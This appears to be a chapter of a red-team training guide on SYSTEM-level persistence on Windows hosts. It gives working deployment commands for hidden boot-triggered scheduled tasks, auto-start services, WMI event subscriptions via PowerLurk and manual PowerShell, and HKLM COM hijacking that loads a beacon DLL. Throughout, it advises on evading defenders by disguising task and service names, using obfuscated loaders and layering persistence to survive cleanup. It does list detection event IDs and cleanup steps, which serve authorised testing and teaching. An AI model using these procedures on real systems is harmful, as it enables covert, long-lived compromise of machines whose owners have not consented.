# Host Persistence (Reprised)


After achieving privileged access on a host, a second round of persistence ensures that elevated level of access survives reboots, patches, or mitigation of the original escalation vector. These techniques run payloads as SYSTEM without requiring re-exploitation. Unlike user-level persistence from the earlier chapter, every technique here requires administrative privileges to deploy.


---


## Scheduled Tasks (SYSTEM)


The Windows Task Scheduler can execute tasks as SYSTEM via XML task definitions. A boot trigger fires when the machine starts, re-establishing elevated access automatically.

| XML Element | Purpose |
| --- | --- |
| `BootTrigger` | Fires when the computer boots |
| `NT AUTHORITY\SYSTEM` (UserId) | Runs the task as SYSTEM |
| `HighestAvailable` (RunLevel) | Requests maximum privileges |
| `Hidden` | Hides the task from the default Task Scheduler view |
| `AllowStartOnDemand` | Permits manual trigger for testing |

### Task XML Definition

```xml
<Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <Triggers>
    <BootTrigger>
      <Enabled>true</Enabled>
    </BootTrigger>
  </Triggers>
  <Principals>
    <Principal>
      <UserId>NT AUTHORITY\SYSTEM</UserId>
      <RunLevel>HighestAvailable</RunLevel>
    </Principal>
  </Principals>
  <Settings>
    <AllowStartOnDemand>true</AllowStartOnDemand>
    <Enabled>true</Enabled>
    <Hidden>true</Hidden>
  </Settings>
  <Actions>
    <Exec>
      <Command>C:\Windows\System32\debug_svc.exe</Command>
    </Exec>
  </Actions>
</Task>
```

### Deployment

Upload the payload:

```
cd C:\Windows\System32
upload C:\Payloads\beacon_x64.exe
mv beacon_x64.exe debug_svc.exe
```

Register the scheduled task:

```
schtaskscreate \Beacon XML CREATE
```

### Testing

Manually trigger the task without waiting for a reboot:

```
shell schtasks /run /tn \Beacon
```

### Cleanup

```
schtasksdelete \Beacon
rm C:\Windows\System32\debug_svc.exe
```

### OPSEC

- Task creation generates Event ID 4698 in the Security log. Use a task name that blends with legitimate system tasks (e.g., `\Microsoft\Windows\Diagnostics\Scheduled`).
- Dropping an EXE into `C:\Windows\System32` draws scrutiny. Consider placing the binary in a path used by legitimate third-party software, such as `C:\Program Files\Common Files\`.
- Boot-triggered tasks execute before any user logs in. If using a bind payload (TCP or SMB), it will be listening immediately but no one will connect until the operator explicitly does so — which makes bind payloads behave more like real services.
- The `Hidden` flag only hides the task from the Task Scheduler GUI when "Show Hidden Tasks" is disabled. It does not hide from `schtasks /query /v` or from Sysmon.


---


## Windows Services


Creating a custom Windows service provides SYSTEM-level persistence that starts automatically on boot. Unlike hijacking an existing service for privilege escalation, creating a new service avoids breaking legitimate functionality.

| Parameter | Value | Description |
| --- | --- | --- |
| `START_TYPE` | `2` (AUTO_START) | Service starts automatically on boot |
| `SERVICE_TYPE` | `10` (WIN32_OWN) | Runs in its own process |
| `ERROR_CONTROL` | `0` (IGNORE) | Boot continues if the service fails |
| `SERVICE_START_NAME` | `LocalSystem` | Runs as SYSTEM by default |

The payload must be a service executable (SVC EXE) that implements the Service Control Manager interface. A standard EXE will be killed by SCM after roughly 30 seconds when it fails to register as a service.

### Deployment

Upload and rename the payload:

```
cd C:\Windows\System32
upload C:\Payloads\beacon_x64.svc.exe
mv beacon_x64.svc.exe debug_svc.exe
```

Create the service:

```
sc_create dbgsvc "Debug Service" C:\Windows\System32\debug_svc.exe "Windows Debug Service" 0 2 3
```

Parameters: `[service_name] [display_name] [binary_path] [description] [error_control] [start_type] [service_type]`

Verify:

```
sc_qc dbgsvc
```

### Alternative: SharPersist

```
execute-assembly C:\Tools\SharPersist\SharPersist.exe -t service -c "C:\Windows\legit-svc.exe" -n "legit-svc" -m add
run sc config "legit-svc" start= auto
```

### Connecting After Reboot

If using a bind payload:

```
connect localhost 4444
```

### Cleanup

```
sc_stop dbgsvc
sc_delete dbgsvc
rm C:\Windows\System32\debug_svc.exe
```

### OPSEC

- Service creation generates Event ID 7045 (System) and Event ID 4697 (Security). Use a display name and description that matches the environment.
- Services running from `System32` may receive extra scrutiny. Place binaries in paths used by legitimate third-party software.
- A service that immediately stops after boot may appear suspicious. Bind payloads (TCP/SMB) that wait for connections behave more like real services than egress beacons that immediately generate outbound traffic.
- The service description field is displayed in `services.msc` — a convincing description reduces the chance of manual discovery.


---


## WMI Event Subscriptions


WMI event subscriptions provide persistence that survives reboots by storing trigger logic in the WMI repository rather than on the filesystem or in the registry. Three WMI objects work together to trigger arbitrary actions when system events occur.

| WMI Component | Class | Role |
| --- | --- | --- |
| Event Filter | `__EventFilter` | WQL query that matches on a trigger event |
| Event Consumer | `CommandLineEventConsumer` or `ActiveScriptEventConsumer` | Action to execute when the filter triggers |
| Binding | `__FilterToConsumerBinding` | Links a filter to a consumer |

### WQL Query Types

| Query Type | Syntax | Use Case |
| --- | --- | --- |
| Instance | `SELECT * FROM Win32_Process WHERE Name = 'notepad.exe'` | Snapshot of current state |
| Event | `SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE ...` | Fire when a future event matches |

### Consumer Types

| Consumer Class | Payload Method |
| --- | --- |
| `CommandLineEventConsumer` | Executes an OS command line |
| `ActiveScriptEventConsumer` | Executes embedded VBScript or JScript |

### Useful Event Triggers

| Trigger | WQL Filter |
| --- | --- |
| Process start | `SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name = 'notepad.exe'` |
| Workstation locked | `SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_NTLogEvent' AND TargetInstance.EventCode = '4800'` |
| Firewall packet drop | `SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_NTLogEvent' AND TargetInstance.EventCode = '5152'` |

The firewall drop trigger is particularly useful for on-demand remote activation: enable the Audit Filtering Platform Packet Drop policy on the target, then trigger the payload by sending a packet to a specific dropped port.

### Deployment with PowerLurk

```
cd C:\Windows
upload C:\Payloads\dns_x64.exe
powershell-import C:\Tools\PowerLurk.ps1
powershell Register-MaliciousWmiEvent -EventName WmiBackdoor -PermanentCommand "C:\Windows\dns_x64.exe" -Trigger ProcessStart -ProcessName notepad.exe
```

Verify:

```powershell
Get-WmiEvent -Name WmiBackdoor
```

### Manual Deployment

Create the event filter:

```powershell
$filterArgs = @{
  EventNamespace = 'root/cimv2'
  Name = "Test Filter"
  Query = "SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name = 'notepad.exe'"
  QueryLanguage = 'WQL'
}
$filter = Set-WmiInstance -Namespace root/subscription -Class __EventFilter -Arguments $filterArgs
```

Create the consumer:

```powershell
$consumerArgs = @{
  Name = "Test Consumer"
  CommandLineTemplate = "%COMSPEC% /c C:\Windows\dns_x64.exe"
}
$consumer = Set-WmiInstance -Namespace root/subscription -Class CommandLineEventConsumer -Arguments $consumerArgs
```

Bind filter to consumer:

```powershell
$filterToConsumerArgs = @{
  Filter = $filter
  Consumer = $consumer
}
Set-WmiInstance -Namespace root/subscription -Class __FilterToConsumerBinding -Arguments $filterToConsumerArgs
```

Verify the binding:

```powershell
Get-WmiObject -Namespace root/subscription -Class __FilterToConsumerBinding
```

### Cleanup

```powershell
Get-WmiEvent -Name WmiBackdoor | Remove-WmiObject
```

Or for manual subscriptions:

```powershell
Get-WmiObject -Namespace root/subscription -Class __EventFilter -Filter "Name='Test Filter'" | Remove-WmiObject
Get-WmiObject -Namespace root/subscription -Class CommandLineEventConsumer -Filter "Name='Test Consumer'" | Remove-WmiObject
Get-WmiObject -Namespace root/subscription -Class __FilterToConsumerBinding | Where-Object { $_.Filter -like '*Test Filter*' } | Remove-WmiObject
```

### OPSEC

- Permanent WMI subscriptions are stored in `C:\Windows\System32\wbem\Repository`. Defenders can enumerate them with `Get-WMIObject -Namespace root\subscription -Class __FilterToConsumerBinding`.
- Sysmon Event IDs 19, 20, and 21 detect WMI filter, consumer, and binding creation respectively.
- PowerLurk uses `Win32_ProcessStartTrace` which is an intrinsic event class — it triggers faster than extrinsic queries because it doesn't require a `WITHIN` polling interval.
- Temporary event registrations (`Register-WmiEvent`) are process-scoped and do not persist across reboots. They are useful only for testing filters before deploying permanent subscriptions.
- WMI subscriptions are one of the most resilient persistence mechanisms because they don't rely on registry keys or obvious filesystem artifacts. However, the WMI repository itself is a well-known forensic target.


---


## COM Hijacking (Elevated)


COM hijacking at the HKLM level provides machine-wide persistence that triggers for any user who causes the hijacked COM object to load. The mechanics are the same as user-level COM hijacking, but writing to `HKLM\Software\Classes\CLSID` requires administrative privileges.

### When to Use HKLM over HKCU

| Factor | HKCU | HKLM |
| --- | --- | --- |
| Privileges required | None | Administrator |
| Scope | Current user only | All users on the machine |
| Trigger | Current user causes COM load | Any user causes COM load |
| Detection | Often missed in autorun checks | More likely to be audited |

HKLM COM hijacking is appropriate when you need persistence that fires regardless of which user logs in, or when the target COM object is loaded by a SYSTEM-level process.

### Deployment

Identify a suitable CLSID through Process Monitor analysis (same methodology as user-level hijacking). Then modify the HKLM entry:

```powershell
Set-ItemProperty -Path "HKLM:\Software\Classes\CLSID\{TARGET-CLSID}\InprocServer32" -Name "(Default)" -Value "C:\Windows\System32\beacon.dll"
```

Or create a new HKLM entry for a phantom COM object:

```powershell
New-Item -Path "HKLM:\Software\Classes\CLSID\{TARGET-CLSID}\InprocServer32" -Value "C:\Windows\System32\beacon.dll" -Force
New-ItemProperty -Path "HKLM:\Software\Classes\CLSID\{TARGET-CLSID}\InprocServer32" -Name "ThreadingModel" -Value "Both"
```

### OPSEC

- HKLM COM modifications are more visible than HKCU because they affect all users and appear in broader registry audits.
- Modifying an existing CLSID's `InprocServer32` value may break the original application unless the payload DLL proxies calls to the original.
- Sysmon Event ID 13 captures the registry modification.


---


## Choosing an Elevated Persistence Technique


| Scenario | Recommended Technique |
| --- | --- |
| Need SYSTEM on boot, minimal footprint | Scheduled Task with boot trigger |
| Need a long-lived, service-like process | Windows Service |
| Need event-driven activation (process start, lock, etc.) | WMI Event Subscription |
| Need machine-wide persistence via application loading | HKLM COM Hijacking |
| Need maximum resilience against partial cleanup | Deploy two independent techniques |

### Layering Persistence

On high-value hosts, deploy two independent elevated persistence mechanisms using different trigger types and artifact locations. For example:

1. A Windows service with auto-start for reliable boot-time access
2. A WMI event subscription triggered on a specific event for on-demand reactivation

If defenders find and remove the service, the WMI subscription remains. If they clean the WMI repository, the service survives. The two mechanisms have different detection surfaces, making it unlikely both are discovered simultaneously.


---


## General OPSEC Considerations


- Every elevated persistence mechanism leaves artifacts — the question is where defenders look. Scheduled tasks and services are routinely audited; WMI subscriptions and COM hijacks are checked less frequently.
- Payload binaries on disk must survive AV scanning. Consider obfuscated loaders, signed binaries, or DLL side-loading chains rather than raw Beacon executables.
- Bind payloads (TCP, SMB) generate no outbound traffic until the operator connects, making them stealthier at rest than egress beacons. They are ideal for persistent services.
- Name services, tasks, and binaries to match the environment. A "Debug Service" on a development server is plausible; on a reception desk machine, it's suspicious.
- Document all elevated persistence deployments with their cleanup procedures. At engagement end, every artifact must be verifiably removed — administrative persistence mechanisms running after the engagement ends create real security risk for the client.
- Test elevated persistence in a lab that matches the target's security stack. Untested persistence that triggers an alert on first execution defeats its purpose.
